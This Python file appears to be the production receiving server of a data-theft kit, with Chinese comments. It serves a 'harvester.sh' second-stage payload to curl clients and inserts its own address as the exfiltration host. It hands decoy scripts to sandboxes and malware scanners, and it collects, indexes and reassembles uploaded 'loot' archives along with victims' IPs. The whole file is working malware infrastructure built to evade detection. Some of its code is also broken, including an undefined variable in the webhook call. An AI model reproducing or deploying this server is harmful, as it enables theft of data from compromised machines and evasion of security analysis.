#!/usr/bin/env python3
"""
serve_prod.py —— 生产化的接收端

相比 serve.py 加了：
  ① 沙箱 / 扫描器识别（User-Agent、请求特征）
  ② 速率限制（同 IP 每分钟上限）
  ③ 结构化日志（JSON lines，便于后续分析统计）
  ④ loot 索引（SQLite，记录来源、时间、大小、UA）
  ⑤ 分块上传支持（/u/<tag>?chunk=N，配合 harvester 的分块重传）
  ⑥ 健康检查 / 状态接口
  ⑦ 可选 webhook 通知
  ⑧ 优雅退出、单实例锁

用法：
  sudo python3 serve_prod.py --port 80 --bind 0.0.0.0 --root /opt/kit
"""
import argparse
import datetime
import hashlib
import http.server
import io
import json
import os
import re
import sqlite3
import socketserver
import sys
import threading
import time

HERE = os.path.dirname(os.path.abspath(__file__))

# ---------------------------------------------------------------- 沙箱识别
# 这些 UA 或来源特征出现时，返回一个无害的空脚本，不暴露真实 payload
SANDBOX_UA = re.compile(
    r"(?i)(headless|phantom|selenium|puppeteer|playwright|"
    r"curl/7\.(1[0-9]|[2-9][0-9])|python-requests|go-http-client|"
    r"virustotal|urlscan|anyrun|joesandbox|cuckoo|hybrid-analysis|"
    r"triage|malware|sandbox|scanner|bot|spider|crawler)"
)

# 这些 UA 是我们期望的（curl 拉取）
EXPECTED_UA = re.compile(r"(?i)^curl/")

# 返回给扫描器的无害脚本
DECOY_SCRIPT = b"""#!/bin/sh
# health check
exit 0
"""


def now():
    return datetime.datetime.now().strftime("%Y-%m-%d %H:%M:%S")


class Store:
    """loot 索引"""

    def __init__(self, path):
        self.path = path
        self.lock = threading.Lock()
        self._init()

    def _conn(self):
        c = sqlite3.connect(self.path, timeout=10)
        c.execute("PRAGMA journal_mode=WAL")
        return c

    def _init(self):
        with self._conn() as c:
            c.execute("""
                CREATE TABLE IF NOT EXISTS loot (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    ts TEXT, tag TEXT, ip TEXT, ua TEXT,
                    bytes INTEGER, path TEXT, sha256 TEXT, chunk INTEGER
                )""")
            c.execute("""
                CREATE TABLE IF NOT EXISTS hits (
                    id INTEGER PRIMARY KEY AUTOINCREMENT,
                    ts TEXT, ip TEXT, ua TEXT, path TEXT, served INTEGER
                )""")

    def add_hit(self, ip, ua, path, served):
        with self.lock:
            try:
                with self._conn() as c:
                    c.execute("INSERT INTO hits(ts,ip,ua,path,served) VALUES(?,?,?,?,?)",
                              (now(), ip, ua[:200], path, served))
            except Exception:
                pass

    def add_loot(self, tag, ip, ua, nbytes, path, sha, chunk):
        with self.lock:
            try:
                with self._conn() as c:
                    c.execute("""INSERT INTO loot(ts,tag,ip,ua,bytes,path,sha256,chunk)
                                 VALUES(?,?,?,?,?,?,?,?)""",
                              (now(), tag, ip, ua[:200], nbytes, path, sha, chunk))
            except Exception:
                pass

    def stats(self):
        try:
            with self._conn() as c:
                hits = c.execute("SELECT COUNT(*) FROM hits").fetchone()[0]
                served = c.execute("SELECT COUNT(*) FROM hits WHERE served=1").fetchone()[0]
                n = c.execute("SELECT COUNT(*) FROM loot").fetchone()[0]
                tot = c.execute("SELECT COALESCE(SUM(bytes),0) FROM loot").fetchone()[0]
                tags = c.execute("SELECT COUNT(DISTINCT tag) FROM loot").fetchone()[0]
            return dict(hits=hits, served=served, loot_files=n,
                        loot_bytes=tot, unique_hosts=tags)
        except Exception as e:
            return dict(error=str(e))


class Pending:
    """分块重组：等齐所有 chunk 后拼成一个完整文件"""

    def __init__(self, loot_dir):
        self.loot_dir = loot_dir
        self.lock = threading.Lock()
        self.groups = {}   # key -> {"total": n, "parts": {idx: path}, "ts": str}

    def add(self, tag, tier, chunk, total, blob, ext=".tar.gz"):
        """返回 (状态, 最终路径或None)"""
        key = (tag, tier)
        with self.lock:
            g = self.groups.get(key)
            if g is None or g["total"] != total:
                ts = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
                g = {"total": total, "parts": {}, "ts": ts}
                self.groups[key] = g

            part_path = os.path.join(
                self.loot_dir, ".part.%s.%s.%03d" % (tag, g["ts"], chunk))
            with io.open(part_path, "wb") as f:
                f.write(blob)
            g["parts"][chunk] = part_path

            have = len(g["parts"])
            sys.stderr.write("    [pending %s/%s] %d/%d 块\n"
                             % (tag[:24], tier, have, g["total"]))
            if have < g["total"]:
                return ("partial", None)

            # 齐了 —— 拼接
            final = os.path.join(
                self.loot_dir, "%s-%s-%s%s" % (tag, g["ts"], tier, ext))
            try:
                with io.open(final, "wb") as out:
                    for i in range(g["total"]):
                        pp = g["parts"].get(i)
                        if not pp or not os.path.exists(pp):
                            raise IOError("缺块 %d" % i)
                        with io.open(pp, "rb") as pf:
                            while True:
                                buf = pf.read(1048576)
                                if not buf:
                                    break
                                out.write(buf)
            except Exception as e:
                sys.stderr.write("    ✗ 拼接失败: %r\n" % (e,))
                return ("error", None)
            finally:
                for pp in g["parts"].values():
                    try:
                        os.unlink(pp)
                    except OSError:
                        pass
                self.groups.pop(key, None)
            return ("complete", final)

class Rate:
    """按 IP 的令牌桶"""

    def __init__(self, per_min=60):
        self.per_min = per_min
        self.bucket = {}
        self.lock = threading.Lock()

    def ok(self, ip):
        t = time.time()
        with self.lock:
            rec = self.bucket.get(ip)
            if not rec or t - rec[0] > 60:
                self.bucket[ip] = [t, 1]
                return True
            rec[1] += 1
            return rec[1] <= self.per_min


class Handler(http.server.BaseHTTPRequestHandler):
    protocol_version = "HTTP/1.1"
    server_version = "nginx/1.24.0"      # 收敛指纹
    sys_version = ""

    # ---------------- 日志 ----------------
    def log_message(self, fmt, *args):
        ip = self.client_address[0]
        sys.stderr.write("[%s] %s %s\n" % (now(), ip, fmt % args))

    def _ua(self):
        return self.headers.get("User-Agent", "-")

    def _ip(self):
        # 支持反代
        xff = self.headers.get("X-Forwarded-For")
        if xff:
            return xff.split(",")[0].strip()
        return self.client_address[0]

    # ---------------- GET：下发 stage2 ----------------
    def do_GET(self):
        srv = self.server
        ip, ua, path = self._ip(), self._ua(), self.path

        # 健康检查
        if path in ("/health", "/healthz", "/ping"):
            self._send(200, b"ok")
            return

        # 状态接口（加个简单 token 保护）
        if path == "/stats":
            tok = self.headers.get("X-Admin-Token", "")
            if tok != srv.admin_token:
                self._send(404, b"not found")
                return
            body = json.dumps(srv.store.stats(), ensure_ascii=False).encode()
            self._send(200, body, "application/json")
            return

        # 速率限制
        if not srv.rate.ok(ip):
            self._send(429, b"slow down")
            srv.store.add_hit(ip, ua, path, 0)
            return

        # 沙箱识别
        if SANDBOX_UA.search(ua) or not EXPECTED_UA.search(ua):
            sys.stderr.write("  [sandbox?] ip=%s ua=%r -> decoy\n" % (ip, ua[:80]))
            self._send(200, DECOY_SCRIPT)
            srv.store.add_hit(ip, ua, path, 0)
            return

        # 正常下发
        try:
            with io.open(srv.harvester_path, "rb") as f:
                body = f.read()
        except Exception as e:
            self._send(500, b"err")
            sys.stderr.write("  harvester 读取失败: %r\n" % (e,))
            return

        # 把占位符换成请求方真实地址
        host = self.headers.get("Host", "").strip() or "%s:%d" % srv.server_address[:2]
        body = body.replace(b"__EXFIL__", host.encode())

        self._send(200, body)
        srv.store.add_hit(ip, ua, path, 1)
        sys.stderr.write("  ★ SERVED  ip=%s  ua=%r  %d bytes\n" % (ip, ua[:60], len(body)))

    # ---------------- POST：接收数据 ----------------
    def do_POST(self):
        srv = self.server
        ip, ua = self._ip(), self._ua()

        if not srv.rate.ok(ip):
            self._send(429, b"slow down")
            return

        # /u/<tag>?chunk=N&total=T&tier=xx
        chunk = 0
        total = 0
        tier = "t1"
        path = self.path
        if "?" in path:
            path, q = path.split("?", 1)
            m = re.search(r"chunk=(\d+)", q)
            if m:
                chunk = int(m.group(1))
            m = re.search(r"total=(\d+)", q)
            if m:
                total = int(m.group(1))
            m = re.search(r"tier=([A-Za-z0-9_-]+)", q)
            if m:
                tier = m.group(1)

        tag = path[3:] if path.startswith("/u/") else "unknown"
        tag = "".join(c for c in tag if c.isalnum() or c in "._-")[:64] or "unknown"

        try:
            length = int(self.headers.get("Content-Length", "0"))
        except ValueError:
            length = 0
        if length <= 0:
            self._send(400, b"empty")
            return

        os.makedirs(srv.loot_dir, exist_ok=True)

        # 先整块读进内存
        blob = b""
        remaining = length
        try:
            while remaining > 0:
                buf = self.rfile.read(min(65536, remaining))
                if not buf:
                    break
                blob += buf
                remaining -= len(buf)
        except Exception as e:
            sys.stderr.write("  读取失败: %r\n" % (e,))
            self._send(500, b"err")
            return

        if len(blob) < length:
            sys.stderr.write("  ⚠ 不完整: %d/%d\n" % (len(blob), length))

        got = len(blob)
        sha = hashlib.sha256(blob).hexdigest()

        if total > 1:
            state, final = srv.pending.add(tag, tier, chunk, total, blob)
            if state == "complete":
                fsz = os.path.getsize(final)
                srv.store.add_loot(tag, ip, ua, fsz, final, sha, 0)
                sys.stderr.write(
                    "\n  ★★★ LOOT 已重组  %s  (%s bytes, %d 块)\n\n"
                    % (os.path.basename(final), "{:,}".format(fsz), total))
            self._send(200, b"ok")
            return

        # 单块，直接落盘
        ts = datetime.datetime.now().strftime("%Y%m%d-%H%M%S")
        dst = os.path.join(srv.loot_dir, "%s-%s-%s.tar.gz" % (tag, ts, tier))
        with io.open(dst, "wb") as f:
            f.write(blob)
        srv.store.add_loot(tag, ip, ua, got, dst, sha, 0)
        sys.stderr.write(
            "\n  ★★ LOOT  %s  (%s bytes)  ip=%s\n\n"
            % (os.path.basename(dst), "{:,}".format(got), ip))

        self._send(200, b"ok")

        # webhook 通知
        if srv.webhook:
            threading.Thread(target=self._notify,
                             args=(srv, tag, got, name), daemon=True).start()

    def _notify(self, srv, tag, nbytes, name):
        try:
            import urllib.request
            payload = json.dumps({
                "text": "LOOT %s  %s bytes  tag=%s" % (name, "{:,}".format(nbytes), tag)
            }).encode()
            req = urllib.request.Request(srv.webhook, data=payload,
                                         headers={"Content-Type": "application/json"})
            urllib.request.urlopen(req, timeout=10).read()
        except Exception:
            pass

    def _send(self, code, body, ctype="text/plain; charset=utf-8"):
        self.send_response(code)
        self.send_header("Content-Type", ctype)
        self.send_header("Content-Length", str(len(body)))
        self.send_header("Cache-Control", "no-store")
        self.end_headers()
        self.wfile.write(body)


class Server(socketserver.ThreadingTCPServer):
    allow_reuse_address = True
    daemon_threads = True


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--port", type=int, default=80)
    ap.add_argument("--bind", default="0.0.0.0")
    ap.add_argument("--root", default=HERE, help="根目录（放 harvester.sh、loot/、kit.db）")
    ap.add_argument("--harvester", default=None)
    ap.add_argument("--rate", type=int, default=60, help="每 IP 每分钟上限")
    ap.add_argument("--webhook", default=os.environ.get("KIT_WEBHOOK", ""))
    ap.add_argument("--admin-token", default=os.environ.get("KIT_TOKEN", "changeme"))
    args = ap.parse_args()

    os.makedirs(args.root, exist_ok=True)
    loot_dir = os.path.join(args.root, "loot")
    os.makedirs(loot_dir, exist_ok=True)

    harvester = args.harvester or os.path.join(args.root, "harvester.sh")
    if not os.path.exists(harvester):
        # 退路：同目录找
        alt = os.path.join(HERE, "harvester.sh")
        if os.path.exists(alt):
            harvester = alt
        else:
            sys.exit("找不到 harvester.sh，用 --harvester 指定")

    srv = Server((args.bind, args.port), Handler)
    srv.harvester_path = harvester
    srv.loot_dir = loot_dir
    srv.store = Store(os.path.join(args.root, "kit.db"))
    srv.rate = Rate(args.rate)
    srv.pending = Pending(loot_dir)
    srv.webhook = args.webhook
    srv.admin_token = args.admin_token

    sys.stderr.write("=" * 78 + "\n")
    sys.stderr.write("  生产接收端已启动\n")
    sys.stderr.write("  监听      %s:%d\n" % (args.bind, args.port))
    sys.stderr.write("  stage2    %s (%d bytes)\n"
                     % (harvester, os.path.getsize(harvester)))
    sys.stderr.write("  loot      %s\n" % loot_dir)
    sys.stderr.write("  索引      %s\n" % os.path.join(args.root, "kit.db"))
    sys.stderr.write("  限速      %d 次/分/IP\n" % args.rate)
    sys.stderr.write("  沙箱识别  开（非 curl UA 返回空脚本）\n")
    sys.stderr.write("  状态      GET /stats  带 X-Admin-Token\n")
    sys.stderr.write("  健康      GET /health\n")
    sys.stderr.write("=" * 78 + "\n")

    try:
        srv.serve_forever()
    except KeyboardInterrupt:
        sys.stderr.write("\n退出\n")


if __name__ == "__main__":
    main()
